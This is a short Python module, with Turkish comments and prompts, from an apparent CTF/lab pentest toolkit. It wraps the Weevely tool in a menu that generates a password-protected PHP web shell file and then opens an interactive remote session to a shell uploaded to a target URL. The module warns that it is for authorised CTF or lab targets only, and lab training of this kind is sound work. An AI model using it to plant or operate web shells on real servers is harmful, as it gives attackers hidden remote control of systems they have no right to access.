"""
WEEVELY Modülü - PHP web shell üretimi ve uzak sunucuya bağlantı yönetimi.
"""

from Tools.common import (
    RED,
    RESET,
    ask_non_empty,
    print_module_header,
    run_command,
)

OPTIONS = [
    ("1", "generate <şifre> <çıktı.php> : Parola korumalı PHP web shell dosyası üretir"),
    ("2", "<url> <şifre>                 : Yüklenmiş Weevely shell URL'sine bağlanır"),
]


def run() -> None:
    """Weevely menüsünü çalıştırır."""
    print_module_header(
        category_title="WEEVELY (PHP Web Shell)",
        description="CTF hedeflerinde parola korumalı PHP web shell oluşturur ve uzak terminal oturumu açar.",
        options=OPTIONS,
        warning="Sadece CTF/lab ortamında, izinli hedeflerde kullanın.",
    )

    while True:
        choice = input("Seçim (ID): ").strip()
        if choice == "0":
            return

        if choice == "1":
            password = ask_non_empty("Shell parolası: ")
            out_file = ask_non_empty("Çıktı dosya adı (örn: shell.php): ")
            run_command(
                ["weevely", "generate", password, out_file],
                param_notes="generate <şifre> <dosya>: Belirtilen şifreyle korunan gizli PHP web shell üretir.",
            )
            return

        if choice == "2":
            url = ask_non_empty("Yüklenmiş Shell URL (örn: http://target/uploads/shell.php): ")
            password = ask_non_empty("Shell parolası: ")
            run_command(
                ["weevely", url, password],
                param_notes="<url> <şifre>: Hedef sunucudaki Weevely PHP shell'e etkileşimli bağlantı kurar.",
            )
            return

        print(f"{RED}[!] Geçersiz ID{RESET}")
